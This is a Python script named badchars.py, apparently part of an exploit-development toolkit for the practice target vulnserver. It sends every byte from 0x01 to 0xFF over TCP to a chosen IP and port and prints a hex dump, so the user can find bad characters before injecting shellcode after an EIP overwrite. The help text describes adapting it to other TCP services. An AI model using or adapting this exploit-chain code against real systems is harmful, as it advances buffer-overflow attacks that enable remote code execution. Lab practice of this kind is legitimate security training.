import socket
import argparse
import sys

def print_help():
    print("""
Badcharacter Checker for Buffer Overflow Vulnerability Detection & Preparation for Shellcode Injection
------------------------------------------------------------------------------------------------------

SYNOPSIS
    python3 badchars.py [-i IP] [-p PORT] [-h] [--help]
    python3 badchars.py [--ip IP] [--port PORT] [-h] [--help]

DESCRIPTION
    Designed to check Overwrite Capability to EIP in buffer overflow vulnerabilities by sending a fixed pattern at offset.
    Use after verify jump from EIP to ESP using jump.py - Ideal for testing vulnserver by Sorathiya Viral.    
    
    Tested with vulnserver only, but can be adapted for other TCP services by modifying the payload and response handling logic.

OPTIONS
    -i IP       --ip IP             Target IP address (REQUIRED)
    -p PORT     --port PORT         Target TCP port (REQUIRED) [1-65535]

    -h          --help              Show this help message and exit

VALID ARGUMENTS
    IP          : valid IPv4 format (xxx.xxx.xxx.xxx)
    PORT        : 1-65535

AUTHOR
    Sorathiya Viral - https://github.com/Sorathiya-Viral

VERSION
    2.0 (2026-02-15)
    """)
    sys.exit(0)


def validate_args(ip, port):
    """
    Standalone argument validator - returns True/False only.
    Note: This is a basic validation and can be enhanced with more robust checks
    """
    # IP validation (basic IPv4 format check)
    ip_parts = ip.strip().split('.')
    if len(ip_parts) != 4:
        return False
    for part in ip_parts:
        if not part.isdigit():
            return False
        num = int(part)
        if num < 0 or num > 255:
            return False
    
    # Port validation
    if not isinstance(port, int) or not (1 <= port <= 65535):
        return False
    
    return True

def print_comparable_payload(payload):
    """Print payload in fixed hex+ASCII format for badchar comparison"""
    print("============================== MEMORY WALK / 256 =============================\n")
    
    for i in range(0, len(payload), 16):
        chunk = payload[i:i+16]
        offset = i
        hex_str = " ".join(f"{b:02X}" for b in chunk)
        ascii_str = "".join(chr(b) if 32 <= b <= 126 else "." for b in chunk)
        print(f"0x0000{offset:04X}: {hex_str:<48}| {ascii_str}")


def main(TARGET_IP, TARGET_PORT):

    if not validate_args(TARGET_IP, TARGET_PORT):
        print("\n[!] Invalid arguments provided. Please check the help manual for correct usage.\n")
        sys.exit(1)

    # Common bytes to test; you can remove known bad ones as you discover them
    BADCHAR_TEST = b"".join(bytes([x]) for x in range(1, 256))  # skip \x00 initially if you want

    padding = b"A"
    payload = padding + BADCHAR_TEST

    s = None
    try:
        print(f"[*] Sending following payload of length {len(payload)} for badchar analysis...\n")
        # In your main() function, replace the print(BADCHAR_TEST):
        print_comparable_payload(payload)
        print("\n[!] Check the memory dump for the presence of all bytes in the BADCHAR_TEST set.")
        s = socket.socket()
        s.settimeout(0.5)
        s.connect((TARGET_IP, TARGET_PORT))
        s.sendall(payload)
        
        print(f"\n[+] Payload sent : Check for badchar under memory walk.")
        print("   [!] If found any, remove from you shellcode set.")
        print("   [!] Any byte that disappears, becomes 0x00, or is altered is a badchar.")

        return True
    except Exception as e:
        print(f"\n[!] Connection error : {e}")
        return False
    finally:
        if s:
            try:
                s.close()
            except:
                pass


if __name__ == "__main__":

    for arg in sys.argv[1:]:
        if arg in ['-h', '--help']:
            print_help()

    # Check for no args or help flag first
    if len(sys.argv) == 1:
        print("\n[!] No arguments provided. Use -h or --help for usage information.\n")

    parser = argparse.ArgumentParser(
        add_help=False,
        description='Badcharacter Checker for Buffer Overflow Vulnerability Detection & Preparation for Shellcode Injection.'
    )

    parser.add_argument('-i', '--ip', type=str, required=True, help='Target IP')
    parser.add_argument('-p', '--port', type=int, required=True, help='Target Port')

    try:
        args = parser.parse_args()
        main(args.ip, args.port)
    except SystemExit:
        print("\n[!] Something is wrong with the arguments provided .... Use following Help Manual for correct usage.\n")
        print_help()